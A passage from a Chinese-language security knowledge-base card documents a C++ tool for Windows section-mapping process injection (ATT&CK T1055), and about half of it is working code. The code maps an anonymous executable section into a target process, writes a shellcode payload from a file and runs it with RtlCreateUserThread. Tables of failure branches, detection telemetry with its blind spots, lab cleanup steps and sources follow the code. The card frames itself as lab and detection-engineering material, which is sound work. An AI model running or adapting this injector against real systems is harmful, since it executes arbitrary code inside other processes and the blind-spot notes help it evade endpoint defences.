    LONG st = ctx.nt.create_section(&ctx.hSection, kSectionAccess, &oa, &max_size,
                                    PAGE_EXECUTE_READWRITE, kSecCommit, nullptr);
    // 失败分支：NTSTATUS 为负或句柄为空；此时没有视图需要解除，直接按状态映射退出码（4/3/2）
    if (!NT_SUCCESS(st) || !ctx.hSection) {
        emit_nt_fail(log, "section.create_fail", "NtCreateSection", st, "size=" + std::to_string(ctx.view_size));
        return nt_status_exit(st);
    }
    // 成功日志：记录 Section 大小、原型页保护与 SEC_COMMIT 属性，便于与 ETW-TI/Section 遥测对齐
    log.emit("INFO", "section.created", 0, "section created: size=" + std::to_string(ctx.view_size) +
             " page_prot=PAGE_EXECUTE_READWRITE (0x40) attr=SEC_COMMIT (0x08000000)");

    // 本进程视图：BaseAddress 输入 nullptr 由内核选址；PAGE_READWRITE 仅用于写入
    // 本地 ViewSize 初值取 view_size，返回后为内核实际映射大小；InheritDisposition=CsKfViewUnmap 不向子进程继承
    SIZE_T lv = ctx.view_size;
    st = ctx.nt.map_view(ctx.hSection, GetCurrentProcess(), &ctx.local_base, 0, 0, nullptr,
                         &lv, CsKfViewUnmap, 0, PAGE_READWRITE);
    // 映射失败：记 map.local_fail，清理已创建的 Section（此时无视图），返回按状态分类的退出码
    if (!NT_SUCCESS(st) || !ctx.local_base) { emit_nt_fail(log, "map.local_fail", "NtMapViewOfSection local", st); cleanup_ctx(ctx, log, false); return nt_status_exit(st); }
    // 对齐与大小护栏：返回基址必须 4 KiB 对齐、实际视图大小不小于载荷长度，否则 E_VERIFY（3）并清理
    if ((reinterpret_cast<uintptr_t>(ctx.local_base) % kPageSize) != 0 || lv < payload.size()) {
        log.emit("ERROR", "map.local_fail", 3, "local view alignment/size guard failed: base=" + hex_ptr(ctx.local_base), "E_VERIFY: view alignment");
        cleanup_ctx(ctx, log, false); return 3;
    }
    // 先置映射标志再记日志：此后任何失败路径的 cleanup_ctx 都会解除该视图
    ctx.local_mapped = true;
    log.emit("INFO", "map.local_ok", 0, "local view mapped: base=" + hex_ptr(ctx.local_base) +
             " size=" + std::to_string(lv) + " protect=PAGE_READWRITE (0x04) inherit=ViewUnmap");

    // 目标视图：rwx 为 RWX；rw-then-rx 为 RX（与 Section 的 RWX 原型页兼容，无需额外改保护调用）
    // 视图保护按 --mode 选择：rwx 直接给 PAGE_EXECUTE_READWRITE，默认 rw-then-rx 给 PAGE_EXECUTE_READ
    SIZE_T rv = ctx.view_size;
    ULONG remote_protect = (opt.mode == "rwx") ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
    // 在目标进程地址空间映射同一 Section；remote_base 是目标侧地址，不能与 local_base 混用
    st = ctx.nt.map_view(ctx.hSection, ctx.hProc, &ctx.remote_base, 0, 0, nullptr,
                         &rv, CsKfViewUnmap, 0, remote_protect);
    // 映射失败：cleanup_ctx 会解除已建立的本进程视图并关闭 Section，不创建线程
    if (!NT_SUCCESS(st) || !ctx.remote_base) { emit_nt_fail(log, "map.remote_fail", "NtMapViewOfSection target", st, "protect=" + hex_u32(remote_protect)); cleanup_ctx(ctx, log, false); return nt_status_exit(st); }
    // 返回基址须 4 KiB 对齐；若改造为显式指定 BaseAddress，提示地址与 SectionOffset 须按
    // GetSystemInfo().dwAllocationGranularity（x64 通常 64 KiB）对齐；两端视图地址不可混用。
    // 护栏失败同样按 E_VERIFY（3）处理并清理两端视图与 Section
    if ((reinterpret_cast<uintptr_t>(ctx.remote_base) % kPageSize) != 0 || rv < payload.size()) {
        log.emit("ERROR", "map.remote_fail", 3, "remote view alignment/size guard failed: base=" + hex_ptr(ctx.remote_base), "E_VERIFY: view alignment");
        cleanup_ctx(ctx, log, false); return 3;
    }
    // 置目标视图映射标志并记录基址、大小、保护与继承方式
    ctx.remote_mapped = true;
    log.emit("INFO", "map.remote_ok", 0, "remote view mapped: base=" + hex_ptr(ctx.remote_base) +
             " size=" + std::to_string(rv) + " protect=" + hex_u32(remote_protect) + " inherit=ViewUnmap");

    // 经本进程 RW 视图写字节，同一 Section 物理页在目标视图可见；不经 WriteProcessMemory
    // 写入长度等于载荷实际字节数，且不超过 view_size（页对齐与 16 MiB 上限已在前置步骤保证）
    std::memcpy(static_cast<uint8_t*>(ctx.local_base), payload.data(), payload.size());
    // write.ok 的 bytes 字段记录实际写入字节数；日志不包含载荷内容
    log.emit("INFO", "write.ok", 0, "payload copied into local section view", "", static_cast<long long>(payload.size()));
    // 刷新目标侧指令缓存：失败仅告警不中止（x64 上通常已由内核保证一致性，但仍按规范调用）
    if (!FlushInstructionCache(ctx.hProc, ctx.remote_base, rv)) // 失败仅告警，不中止
        log.emit("WARN", "flush.warn", 0, "FlushInstructionCache failed: GetLastError=" + std::to_string(GetLastError()));

    // 启动线程前解除本进程可写视图，消除 RW 别名；此时绝不解除目标侧视图
    // 解除成功才清 local_mapped；失败则 cleanup_ctx(false) 会再尝试解除本进程视图并解除目标视图
    st = ctx.nt.unmap_view(GetCurrentProcess(), ctx.local_base);
    if (!NT_SUCCESS(st)) {
        emit_nt_fail(log, "unmap.local_fail", "NtUnmapViewOfSection local", st, "before thread start");
        cleanup_ctx(ctx, log, false); return nt_status_exit(st); // 线程未创建，目标视图可安全解除
    }
    ctx.local_mapped = false;
    return 0; // 两视图就绪、载荷已写入、本进程可写视图已解除
}
```
条件：见卡头前提；本段另需目标进程地址空间可映射视图、`--mode` 为 `rwx` 或 `rw-then-rx`，载荷已通过 1 B–16 MiB 校验。
检测/噪声：匿名 Section 对象创建（`NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE, FileHandle=NULL)`）、本进程与目标进程各一次 `NtMapViewOfSection`（`ViewUnmap`）、本进程一次 `NtUnmapViewOfSection`；不经 `WriteProcessMemory`；Sysmon 标准事件无独立 Section 创建/映射事件，可见性来自 ETW-TI、内核回调或用户态 `ntdll` 钩子；`FlushInstructionCache` 失败只多一条 `flush.warn` 日志。

### 11. 远程线程启动、等待回收与 wmain 入口

本段以目标视图基址同时作为 `StartAddress` 与 `StartParameter` 调用 `RtlCreateUserThread`，用 `--wait-ms` 超时等待，再按等待结果与线程退出码分支：线程仍活跃时保留目标视图并退出 2（`E_TIMEOUT`），等待失败退出 4 或 2，正常结束后解除目标视图、`NtClose` Section 并关闭线程句柄。`wmain` 是程序入口，按「配置与载荷加载 → 离线自检 → 注入主流程」调度，把标准异常与未知异常统一映射为退出码 2。目标进程句柄由第 9 段 `run_inject` 的 `proc_guard` 在返回时关闭。

```cpp
// Section映射注入.cpp 第 11/11 段：远程线程启动、等待回收与 wmain 入口
// inject_start_thread_and_reap 以目标视图基址为入口和参数调用 RtlCreateUserThread，带超时等待线程结束，
// 读取退出码后解除目标视图、关闭 Section 与线程句柄；等待超时且线程仍活跃时保留目标视图并返回 2（E_TIMEOUT）。
// wmain 是程序入口：按「配置与载荷加载 → 离线自检 → 注入主流程」调度，并把异常统一映射为退出码 2。
static int inject_start_thread_and_reap(const Options& opt, const Logger& log, InjectCtx& ctx) {
    // RtlCreateUserThread：CreateSuspended=FALSE，栈参数 NULL 用系统默认；
    // StartAddress=StartParameter=remote_base（x64 线程入口 RCX=StartParameter）
    // cid 为调用输出：UniqueThread 是远程线程 ID，日志 tid 直接取自该字段
    CSKF_CLIENT_ID cid{};
    LONG st = ctx.nt.create_thread(ctx.hProc, nullptr, FALSE, 0, nullptr, nullptr,
                                   ctx.remote_base, ctx.remote_base, &ctx.hThread, &cid);
    // 创建失败：此时线程不存在，cleanup_ctx(false) 可安全解除目标视图并关闭 Section
    if (!NT_SUCCESS(st) || !ctx.hThread) {
        emit_nt_fail(log, "thread.create_fail", "RtlCreateUserThread", st);
        cleanup_ctx(ctx, log, false); return nt_status_exit(st);
    }
    // 记录线程创建成功：start 与 param 同为 remote_base，tid 为十进制线程 ID
    log.emit("INFO", "thread.created", 0, "remote thread created: tid=" +
             std::to_string(reinterpret_cast<uintptr_t>(cid.UniqueThread)) +
             " start=" + hex_ptr(ctx.remote_base) + " param=" + hex_ptr(ctx.remote_base));

    // 带超时等待；不使用 INFINITE。仅凭创建成功不能判断载荷执行成功，需看等待与退出码
    // 等待返回值分三类：WAIT_OBJECT_0（已结束）、WAIT_TIMEOUT（超时，需再查线程是否仍活跃）、其他（失败）
    DWORD wait = WaitForSingleObject(ctx.hThread, opt.wait_ms);
    if (wait == WAIT_TIMEOUT) {
        DWORD code = 0;
        // 超时后读线程退出码：仍为 STILL_ACTIVE 说明线程还在目标视图内执行，保留目标视图并退出 2
        if (GetExitCodeThread(ctx.hThread, &code) && code == STILL_ACTIVE) {
            log.emit("WARN", "thread.wait", 2, "WaitForSingleObject timeout, thread still active", "E_TIMEOUT: STILL_ACTIVE");
            cleanup_ctx(ctx, log, true); return 2; // 跳过目标视图解除，避免活跃 RIP 所在页失效
        }
        // 超时边界竞态：等待返回超时但线程恰好已结束，按已结束继续走退出码读取与解除流程
        log.emit("WARN", "thread.wait", 0, "timeout boundary race, thread exited");
    } else if (wait != WAIT_OBJECT_0) {
        // 等待失败：按 GetLastError 分类（拒绝访问 -> 4，其余 -> 2）；线程可能仍在运行，保留目标视图
        DWORD e = GetLastError(); int code = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        log.emit("ERROR", "thread.wait", code, "WaitForSingleObject failed: GetLastError=" + std::to_string(e),
                 (code == 4 ? "E_PERM" : "E_INTERNAL") + ": WaitForSingleObject");
        cleanup_ctx(ctx, log, true); return code;
    }
    // 读取退出码：失败时线程状态不可得，按 E_INTERNAL（2）处理并保留目标视图交给系统回收
    DWORD exit_code = 0;
    if (!GetExitCodeThread(ctx.hThread, &exit_code)) {
        log.emit("ERROR", "thread.exited", 2, "GetExitCodeThread failed", "E_INTERNAL: GetLastError"); cleanup_ctx(ctx, log, true); return 2;
    }
    // 退出码 0 记 INFO，非 0（如 0xC0000005 访问冲突）记 WARN；两者都继续解除目标视图并返回 0
    log.emit(exit_code == 0 ? "INFO" : "WARN", "thread.exited", 0, "remote thread exited: code=" + hex_u32(exit_code));

    // 线程已终止：先解除目标视图，再关闭 Section 与句柄；本进程视图已在启动前解除
    // 解除失败（例如目标进程已退出）只记 ERROR 日志并继续关闭句柄：页面随目标进程回收
    st = ctx.nt.unmap_view(ctx.hProc, ctx.remote_base);
    if (NT_SUCCESS(st)) { ctx.remote_mapped = false;
        log.emit("INFO", "unmap.remote_ok", 0, "target section view unmapped after thread exit: base=" + hex_ptr(ctx.remote_base)); }
    else emit_nt_fail(log, "unmap.remote_fail", "target NtUnmapViewOfSection", st, "thread already exited; teardown reclaims pages");
    // 关闭 Section 句柄：NtClose 失败只降级为 WARN，句柄仍置空防止二次关闭
    LONG cs = ctx.nt.close(ctx.hSection);
    log.emit(NT_SUCCESS(cs) ? "INFO" : "WARN", "cleanup.section", 0, "NtClose(section): " + nt_status_text(cs));
    ctx.hSection = nullptr;
    // 关闭线程句柄并置空；目标进程句柄由 run_inject 中的 proc_guard 在返回时关闭
    CloseHandle(ctx.hThread); ctx.hThread = nullptr;
    // 收尾完成日志：exit_code 记录远程线程退出码，目标进程句柄随后由 proc_guard 关闭
    log.emit("INFO", "cleanup.done", 0, "section handle and process handles closed: exit_code=" + hex_u32(exit_code));
    return 0;
}
// wmain：程序入口（宽字符命令行，避免代码页把非 ASCII 路径转错）。输入 argc/argv；
// 返回进程退出码：0 成功/--help/--selftest 成功；其余由 load_options_and_payload 或 run_inject 返回；
// 未捕获异常（含 std::exception 与未知异常）统一记 fatal 并返回 2（E_INTERNAL），不让异常逃出入口。
static int wmain(int argc, wchar_t** argv) {
    // 选项对象：字段先取编译期宏与结构内默认值，两个路径宏在这里转成宽字符
    Options opt{};
    opt.shellcode_file = wide_from_utf8(CSKF_SHELLCODE_FILE_DEFAULT);
    opt.config_file = wide_from_utf8(CSKF_CONFIG_DEFAULT);
    // 日志器先按宏默认级别建阈值，四层合并完成后再由 load_options_and_payload 更新
    Logger log{}; log.threshold = level_rank(opt.log_level);
    // 载荷缓冲：由配置加载阶段填充；后续注入阶段只读该缓冲
    std::vector<uint8_t> payload;
    // 阶段一：解析命令行、合并四层配置、校验桩文件并读入 payload；返回非 0 即最终退出码
    int rc = load_options_and_payload(argc, argv, opt, payload, log);
    if (rc != 0) return rc; // --help 与 --selftest 此前已返回
    // 阶段二：--selftest 只跑离线自检并返回 0，不进入注入主流程
    if (opt.selftest) return run_selftest(opt, log);
    // 阶段三：注入主流程；try/catch 兜住标准异常与未知异常，统一记 fatal 并返回 2（E_INTERNAL）
    try { return run_inject(opt, log, payload); }
    catch (const std::exception& e) { log.emit("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2; }
    catch (...) { log.emit("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2; }
}
```
条件：见卡头前提；本段另需目标视图已映射、线程入口为可返回的自备桩（如 `31 C0 C3`），`--wait-ms` 在 `100..600000` 内。
检测/噪声：`RtlCreateUserThread` 创建跨进程线程（Sysmon 8 或等价线程创建遥测，`StartAddress` 等于目标视图基址、落在已加载模块之外）；等待超时且线程活跃时保留目标视图并写 `cleanup.skip`；成功路径在线程退出后解除目标视图、关闭 Section 并写 `cleanup.done`；`SEC_COMMIT` 不产生以载荷为 `ImageLoaded` 的 Sysmon 7；`wmain` 的异常分支只写 `fatal` 日志。

## 预期行为与失败分支

默认 `--mode rw-then-rx` 正常链路：四层配置合并并校验 → 读取 `<SHELLCODE_FILE>`（1 B–16 MiB）→ `OpenProcess(0x43A, FALSE, pid)`（`openprocess.ok`）→ `IsWow64Process2` 校验两端均为 `0x8664`（`arch.ok`）→ `NtCreateSection(SECTION_QUERY|MAP_READ|MAP_WRITE|MAP_EXECUTE, ObjectName=NULL, MaximumSize=页对齐长度, PAGE_EXECUTE_READWRITE, SEC_COMMIT, FileHandle=NULL)`（`section.created`）→ 本进程 `NtMapViewOfSection(..., ViewUnmap, 0, PAGE_READWRITE)` 得 `local_base`（`map.local_ok`）→ 目标进程 `NtMapViewOfSection(..., ViewUnmap, 0, PAGE_EXECUTE_READ)` 得 `remote_base`（`map.remote_ok`）→ `memcpy(local_base, payload, size)`（`write.ok`）→ `FlushInstructionCache` → `NtUnmapViewOfSection(GetCurrentProcess(), local_base)`（`unmap.local_ok`）→ `RtlCreateUserThread(hProc, ..., FALSE, 0, NULL, NULL, remote_base, remote_base, &hThread, &cid)`（`thread.created`）→ `WaitForSingleObject(hThread, wait_ms)` 返回 `WAIT_OBJECT_0`（`thread.exited`，无害桩预期 `code=0x0`）→ `NtUnmapViewOfSection(hProc, remote_base)`（`unmap.remote_ok`）→ `NtClose(hSection)` → `CloseHandle(hThread)`、`CloseHandle(hProc)` → 退出 0。`--mode rwx` 仅目标视图保护改为 `PAGE_EXECUTE_READWRITE`，其余顺序相同。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess` 返回 `ERROR_ACCESS_DENIED`，含 PPL/受保护进程） | `openprocess.fail`，未创建 Section，关闭空句柄退出 | 4 | `E_PERM` |
| `--pid 0`/`4`/当前进程 PID 或非十进制；`--mode`、`--wait-ms`、`--log-level` 非法 | 配置校验阶段拒绝，不打开进程 | 1 | `E_ARG`（`fatal`） |
| `CSKF_TARGET_PID=abc`；JSON `target_pid` 为字符串、负数、小数或超过 uint32 | 按 D02 类型校验失败，不打开进程 | 3 | `E_VERIFY`（`fatal`） |
| 注入端非 x64 或目标为 WOW64/32 位/其他架构 | `IsWow64Process2` 比较有效机器类型后记 `arch.fail` | 3 | `E_VERIFY` |
| `<SHELLCODE_FILE>` 不存在、空文件、超过 16 MiB、读取被拒 | `payload.load`，未打开目标进程；分别按不存在/空与超限/拒绝归类 | 1/3/4 | `E_NOT_FOUND`/`E_VERIFY`/`E_PERM` |
| 显式 `--config` 或 `CSKF_CONFIG` 指定文件不存在 | `config.load` 记录失败，不继续合并 | 1 | `E_ARG` |
| JSON 为空、超过 1 MiB、含 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象或尾随内容 | `config.load` 记具体解析错误 | 3 | `E_JSON` |
| `NtCreateSection` 返回 `STATUS_ACCESS_DENIED` / `STATUS_INVALID_PARAMETER` / `STATUS_NO_MEMORY` 等 | `section.create_fail` 记录 NTSTATUS 短名与十六进制值；按状态码分类 | 4/3/2 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `NtMapViewOfSection` 本地或目标视图失败（如 `STATUS_INVALID_PAGE_PROTECTION`、`STATUS_CONFLICTING_ADDRESSES`） | `map.local_fail` 或 `map.remote_fail`；`cleanup()` 逆序解除已映射视图并 `NtClose` Section；不创建线程 | 4/3/2 | 按 NTSTATUS 分类 |
| 返回视图基址未按 4 KiB 对齐或 `ViewSize` 小于载荷长度 | 对齐护栏拒绝启动线程并清理 | 3 | `E_VERIFY` |
| 写入后 `NtUnmapViewOfSection` 解除本进程视图失败 | `unmap.local_fail`，`cleanup(false)` 解除目标视图并关闭 Section，不创建线程 | 按 NTSTATUS | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `FlushInstructionCache` 失败 | 仅 `flush.warn` 告警，继续 `RtlCreateUserThread` | 不改变主流程 | `WARN`，`E_OK` |
| `RtlCreateUserThread` 失败（`STATUS_ACCESS_DENIED`、`STATUS_NO_MEMORY` 等） | `thread.create_fail`；`cleanup(false)` 解除目标视图与关闭 Section；不留下本地可写视图 | 4/3/2 | 按 NTSTATUS 分类 |
| `RtlCreateUserThread` 返回成功但入口实际不可执行或桩异常 | 仅凭函数返回不能判定执行成功；`WaitForSingleObject` 因线程终止返回 `WAIT_OBJECT_0`，`GetExitCodeThread` 可见异常码（如 `0xC0000005`），随后解除目标视图并记录 WARN | 0 | `E_OK`（`WARN`） |
| 等待超时且线程仍为 `STILL_ACTIVE` | `thread.wait` WARN 与 `cleanup.skip`；**不解除目标侧视图**，关闭 Section/线程/进程句柄退出 2；由测试进程销毁或快照恢复回收 | 2 | `E_TIMEOUT` |
| 等待超时边界竞态（期间线程已结束） | 保留 `thread.wait` WARN，读取退出码并解除目标视图 | 0 | `E_OK` |
| `WaitForSingleObject` 返回 `WAIT_FAILED` | `thread.wait` ERROR；`cleanup(true)` 保留目标视图，关闭句柄 | 4/2 | `E_PERM`/`E_INTERNAL` |
| 目标进程终止导致解除目标视图失败 | `unmap.remote_fail` WARN；线程已退出，页面随进程回收，关闭 Section 与句柄后退出 0 | 0 | `E_OK`（`WARN`） |
| `--selftest` | 只做参数/配置合并、桩文件读取与长度校验、日志行自检；不调用 `OpenProcess`/`NtCreateSection`/`NtMapViewOfSection`/`RtlCreateUserThread` | 0 | `selftest.begin`/`selftest.log`/`selftest.ok` |
| `--help` | 打印用法，不写日志、不打开进程 | 0 | — |

## 对应检测观测

以下按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件、阈值与未入库映射均需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)（含 [8_create_remote_thread 配置](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/)、[10_process_access 配置](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access/)）、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 10（ProcessAccess）**：记录进程打开另一进程，字段含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`（按配置开启）；本卡一次 `OpenProcess` 的掩码为 `0x43A`（`CREATE_THREAD|VM_OPERATION|VM_READ|VM_WRITE|QUERY_INFORMATION`），属最小权限组合，只看 `0x1F0FFF`/`0x1FFFFF` 的大掩码规则会漏报；应按 `VM_WRITE|VM_OPERATION` 与 `CREATE_THREAD` 组合关联后续 Section/线程事件。`CallTrace` 是否显示 `ntdll.dll` 起始取决于 Sysmon 配置与调用路径。
- **Section 对象遥测**：`NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE, FileHandle=NULL)` 与两次 `NtMapViewOfSection` 属内核对象操作，Sysmon 标准事件没有独立的 Section 创建/映射事件；可见性来自 ETW-TI（`Microsoft-Windows-Threat-Intelligence` 的 `NtCreateSection`/`NtMapViewOfSection`/`NtUnmapViewOfSection`）、内核回调或用户态 `ntdll` 钩子；对象访问审计 4656/4663 需为目标对象配置 SACL 且默认不记录全部 Section 操作；离线内存取证可用 Volatility 3 `handles` 查看进程持有的 Section 句柄类型与访问权限（见[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md) 第 2.1 节）。**未入库映射：写卡时回填**（Section 对象与匿名可执行映射的专用检测映射条目、具体 ETW-TI 事件 ID 与字段在库内尚未收录，待隔离靶场核对后回填）。
- **匿名可执行内存映射（`MEM_MAPPED` 视图）**：`VirtualQueryEx` 返回的 `MEMORY_BASIC_INFO.Type` 为 `MEM_MAPPED`（区别于 `VirtualAllocEx` 的 `MEM_PRIVATE`），`Protect` 在 `--mode rwx` 下目标视图为 `PAGE_EXECUTE_READWRITE`（0x40），在 `--mode rw-then-rx` 下为 `PAGE_EXECUTE_READ`（0x20），`AllocationBase` 对应匿名 Section，没有磁盘文件路径；离线对应 `vadinfo`/`malfind` 的 VAD 类型、保护与非空内容判据，`malfind` 对 `PrivateMemory=0` 且保护恰为 `PAGE_EXECUTE_WRITECOPY` 的映像 VAD 有排除逻辑，匿名 Section 视图需按实际 `Protection` 字符串与文件映射字段判读，合法 JIT/共享内存可能误报。成功路径在线程结束后即解除目标视图，驻留窗口短，轮询扫描可能错过；超时分支保留目标视图则长期可见。
- **Sysmon 事件 ID 8（CreateRemoteThread）与线程创建遥测**：`RtlCreateUserThread` 在内核侧仍创建跨进程线程，配置事件 8 时可观测 `SourceImage`、`TargetImage`、`NewThreadId`、`StartAddress`、`StartModule`、`StartFunction`；`StartAddress` 等于目标 Section 视图基址，落在任何已加载模块之外，`StartModule`/`StartFunction` 为推断值、预期为空或无法解析。若只按 `CreateRemoteThread` Win32 API 挂钩而不覆盖 `NtCreateThreadEx`/`RtlCreateUserThread`，会漏掉本链；内核线程创建回调或 ETW `Microsoft-Windows-Kernel-Process` 的线程事件可提供补充。**未入库映射：写卡时回填**（`RtlCreateUserThread` 与 `NtCreateThreadEx` 的独立检测映射条目）。
- **Sysmon 事件 ID 7（ImageLoad）与 25（ProcessTampering）**：`SEC_COMMIT` 不经过映像加载器，不产生以载荷为 `ImageLoaded` 的事件 7，也不改写目标进程主映像，通常不触发事件 25；两者缺失不能作为「未注入」的依据。
- **本程序自产日志与进程创建**：工具自身启动可产生 Sysmon 1 / 安全审计 4688，`CommandLine` 含 `--pid`、`--shellcode`、`--mode`；`stderr` 的 `openprocess.ok`、`section.created`、`map.local_ok`、`map.remote_ok`、`write.ok`、`unmap.local_ok`、`thread.created`、`thread.exited`、`unmap.remote_ok`、`cleanup.done` 可与主机遥测按时间、PID 与地址对齐（日志属程序自产留痕，不是系统遥测）。
- **ATT&CK 回填**：`T1055`（Process Injection，基类；[官方页](https://attack.mitre.org/techniques/T1055/)）。库内 Atomic Red Team 的 `T1055.yaml`「Section View Injection」测试（[T1055.yaml 第 99–111 行](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055/T1055.yaml) 与 [InjectView.c](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055/src/x64/InjectView/InjectView.c)）明确使用 `NtCreateSection` → 本地视图写 shellcode → 目标视图 → `RtlCreateUserThread`，与本卡同族，归入 `T1055` 基类。**不勾选子技术**：`T1055.001` 是 DLL 加载、`T1055.002` 是 PE 映像写入、`T1055.003` 是线程上下文劫持、`T1055.004` 是 APC，均不匹配本链的匿名 Section 视图执行；`T1055.012` 是进程镂空替换主映像，本卡不解除目标原映像。

## 清理与回滚

- 正常路径：程序已按「`NtUnmapViewOfSection(hProc, remote_base)` → `NtUnmapViewOfSection(GetCurrentProcess(), local_base)`（实际在线程启动前）→ `NtClose(hSection)` → `CloseHandle(hThread)` → `CloseHandle(hProc)`」完成清理，可核对 `cleanup.done` 日志与目标进程无残留可执行 Section 视图。
- 超时与异常残留：等待超时（`E_TIMEOUT`）或工具被强行终止时，目标侧 Section 视图有意保留，不对活跃线程所在页强行解除；只结束已确认的自建测试进程 `taskkill /PID <TARGET_PID> /F`（或 PowerShell `Stop-Process -Id <TARGET_PID> -Force`），其地址空间与 Section 引用由系统回收。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与产物：删除隔离机 `C:\CSKF\lab\` 下的测试桩（如 `stub.bin`）、编译产物 `Section映射注入.exe` 与 `.obj`、重定向的 `stderr` 日志、临时 `cskf.json` 与测试脚本；确认仓库中只保留本卡 Markdown，无二进制、日志与配置。
- 清理环境变量：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中复核不存在。
- 恢复观测配置：若为采集事件临时修改过 Sysmon 配置或开启 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>` 或恢复快照），删除采集到的 evtx 副本与转储；复验 `Get-Process` 无本卡工具与自建测试进程、测试目录已删除、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-19 需求行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-19 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：观测点、Sysmon 事件与盲区对照。
- [T1055.yaml（Section View Injection，第 99–111 行）](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055/T1055.yaml)、[InjectView.c](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055/src/x64/InjectView/InjectView.c)、[T1055.011 随附 ntddk.h 片段](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055.011/src/ntlib/ntddk.h)：`SEC_COMMIT` 常量、`NtMapViewOfSection`/`RtlCreateUserThread` 原型与调用顺序对照。

### 出处与官方资料（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| NtMapViewOfSection 跨进程映射注入（R-C2X-19） | CyberSecurityKnowledgeFramework 项目（本库原创撰写，项目补写） | 无外部上游原文；库内 `知识库/检测响应/免杀与终端规避/代码卡/注入/Section映射注入.md` | R-C2X-19 首版（2026-12-22） | 项目补写，MIT |
| Atomic Red Team：T1055 Section View Injection 与 `InjectView.c` | Red Canary | <https://github.com/redcanaryco/atomic-red-team> | 库内固定提交 `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6` | MIT（见库内 `LICENSE.txt`） |
| Windows SDK 下载页（Windows 11 SDK） | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> | 基线 10.0.22621；页面列出 10.0.28000.3231（2026-10） | 微软产品与文档条款 |
| OpenProcess / Process Security and Access Rights | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> ；<https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | Windows 10/11 文档（2026-12-22 查阅） | 微软文档条款 |
| IsWow64Process2 / FlushInstructionCache / GetExitCodeThread | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getexitcodethread> | Windows 10/11 文档（2026-12-22 查阅） | 微软文档条款 |
| VirtualQueryEx / Memory Protection Constants / WaitForSingleObject | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualqueryex> ；<https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants> ；<https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject> | Windows 10/11 文档（2026-12-22 查阅） | 微软文档条款 |
